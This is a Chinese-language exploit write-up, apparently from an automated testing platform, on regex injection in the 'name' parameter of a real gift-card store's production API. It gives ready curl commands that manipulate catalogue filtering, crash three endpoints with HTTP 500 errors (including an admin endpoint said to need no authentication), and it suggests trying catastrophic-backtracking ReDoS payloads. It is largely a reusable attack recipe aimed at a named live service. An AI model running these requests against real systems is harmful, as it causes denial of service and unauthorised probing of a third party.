# gcbuying api.gcbuying.com 商品目录 name 参数正则注入（未转义 → 筛选操纵 + 非法正则 500）

## 0. 结论与定位

- 位置：`GET https://api.gcbuying.com/products/cards?page=1&limit=10&name=<payload>`
- 同注入面：`/products/categories?name=`、`/products/cards/admin?name=`（管理视图未鉴权可直连，见同族条目 gcbuying.com-api-管理端礼品卡目录-get-products-cards-admin-未鉴权全量导出）
- 成因：服务端把 `name` 原样编译成正则（类比 `new RegExp(name, 'i')` / `RegExp(name)` 直接拼接），未做 `escapeRegExp`/元字符白名单。
- 验证：2026-11-11 07:24–07:35 (+02:00)，执行机 Git Bash + curl，匿名（无 Cookie / 无 Authorization），经平台记录代理直连生产。
- 原始响应：`/opt/artex/data/tasks/19/i1875/`（e_bracket.txt、z_anchor_end.json、s_rate_asc.json 等）。

## 1. 前置条件

- 能访问 `api.gcbuying.com:443`；证书链不完整，curl 需 `-k`。
- 不需要账号、Cookie、Token —— 公开商品目录接口。
- 本机如挂系统代理，所有请求必须 `--noproxy '*'`，否则出现 502/超时/空响应，结论会被污染。
- 限速：观察期保持 ≥1.5s/请求，避免触发边缘限流。

## 2. 基线语义（先确定 name 是过滤参数）

```bash
curl -sk --noproxy '*' 'https://api.gcbuying.com/products/cards?page=1&limit=10&name=SEPHORA'
```

```http
HTTP/1.1 200 OK
{"data":[...],"total":10,"page":1,"last_page":2,"per_page":10}
```

同名接口的字面量子串计数（用于后续差分）：

| name 值 | total |
|---|---|
| SEPHORA | 10 |
| CHATGPT | 1 |
| VISA | 21 |
| （不带 name） | 439 |

## 3. 元字符生效（核心判据）

### 3.1 锚点 `^`

```bash
curl -sk --noproxy '*' 'https://api.gcbuying.com/products/cards?page=1&limit=10&name=%5ESEPHORA'
# → {"total":8,"page":1,"last_page":1,"per_page":10}
```

字面量搜索 `^SEPHORA` 应当 0 条；实际返回 8 条（只剩以 SEPHORA 开头的），说明 `^` 被正则引擎解释。

### 3.2 或运算 `|`

```bash
curl -sk --noproxy '*' 'https://api.gcbuying.com/products/cards?page=1&limit=10&name=CHATGPT%7CVISA'
# → {"total":22,...}    # 1 (CHATGPT) + 21 (VISA)
```

### 3.3 行尾 `$` 与空白类 `\s`、量词 `*`

```bash
curl -sk --noproxy '*' 'https://api.gcbuying.com/products/cards?page=1&limit=10&name=CHATGPT%5Cs%2A%24'   # → total=1
curl -sk --noproxy '*' 'https://api.gcbuying.com/products/cards?page=1&limit=10&name=CHATGPT%24'           # → total=0
```

`CHATGPT$` 命中 0、`CHATGPT\s*$` 命中 1 ⇒ `$`/`\s`/`*` 全部按正则解释，而非字面量。

## 4. 非法正则 → 500（未捕获异常，证明无白名单/无 try-catch）

```bash
curl -sk --noproxy '*' -i 'https://api.gcbuying.com/products/cards?page=1&limit=10&name=%5B'
```

```http
HTTP/1.1 500 Internal Server Error
{"statusCode":500,"message":"Internal server error"}
```

其余同样 500 的载荷（URL 编码值 / 字符）：`%28` `(`、`%2A` `*`、`%5C` `\`、`%3F` `?`、`a%7B2%2C1%7D` `{2,1}`。

跨端点复现（同一注入面）：

```bash
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' 'https://api.gcbuying.com/products/categories?page=1&limit=10&name=%5B'
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' 'https://api.gcbuying.com/products/cards/admin?page=1&limit=10&name=%5B'
```

两条均 500 ⇒ 同一套 `name` 编译逻辑被三个端点共用。

## 5. 反向对照（排除其它注入假设，避免误判方向）

以下参数**不改变** total（保持 439），说明注入面就是 `name` 的正则串，而不是 Mongo 操作符或其它过滤参数：

```bash
curl -sk --noproxy '*' 'https://api.gcbuying.com/products/cards?page=1&limit=10&name%5B%24ne%5D=zzz'    # name[$ne]=zzz
curl -sk --noproxy '*' 'https://api.gcbuying.com/products/cards?page=1&limit=10&name%5B%24regex%5D=%5ECHAT'  # name[$regex]=^CHAT
# 另外 search / q / category / sort / isDisabled / filter 逐个试，均不改 total
```

判读：`name[$ne]` 被当成键名（未被解析为对象），故非 NoSQL 操作符注入；`name[$regex]` 同样无效 —— 服务端只取 `name` 的字符串值去编译正则。

## 6. 后台前端佐证（说明 name 是设计中的搜索参数，非偶发）

管理端 bundle（`admin_index-82e498e4.js`）中的拼接：

```js
`${Te.productsBaseUrl}/products/cards/admin?page=${Number(t)+1}&limit=5&name=${n}`
```

`n` 即搜索框内容，直接进 query；服务端不做转义即拿去编译正则。

## 7. 判据汇总（以后一击定性）

1. 带 name 返回 200 且 total < 总数 ⇒ 参数参与过滤；
2. `name=%5E<前缀>` 的 total ≠ 字面量搜索的 total ⇒ 正则锚点生效；
3. `name=<A>%7C<B>` 的 total = 两者之和 ⇒ 或运算生效；
4. `name=%5B` 返回 500 ⇒ 非法正则未捕获（同时说明没有白名单/转义）；
5. 三步中任一步不成立就从"疑似"降级，并优先怀疑：参数被 schema 校验（400/422）、已有 try/catch（200 空结果）、或换了匹配实现。

## 8. 影响面与边界（本条目只写已证实的部分）

已证实：
- 任意人可操纵目录筛选结果（锚定 / 并集 / 排除 / 精确行尾），可用来精确统计某前缀/命名规则下的商品数；
- 对 `/products/cards`、`/products/categories`、`/products/cards/admin` 三端点可稳定制造 500（name 型 DoS / 页面瘫痪，前端下拉与列表同时失效）；
- 该报错可作 oracle：能区分"参数进不到正则层"与"进了但被 catch"，用于后续探测同族接口。

未证实（不要引用为结论）：
- 未发现据此读取非公开数据或绕过鉴权的路径；
- 未验证是否存在灾难性回溯（ReDoS）级别的耗时放大 —— 若要试，用 `(a+)+$` 之类嵌套量词配合长串并严格计时，先在低价值端点试。

## 9. 常见失败原因

| 现象 | 原因 |
|---|---|
| total 完全不变 | 该端点 name 未参与过滤或改成精确匹配，换 `/products/categories`、`/products/cards/admin` |
| 400 / 422 | 前置 schema 校验拦住，正则串到不了编译层 |
| `name=%5B` 返回 200 | 服务端已加 try/catch 或已转义，判据失效 |
| 502 / 9B 空响应 | 本机系统代理接管，加 `--noproxy '*'` |
| 500 但 body 是 HTML 网关页 | 打到的不是源站，检查是否走了代理/CDN 错误页 |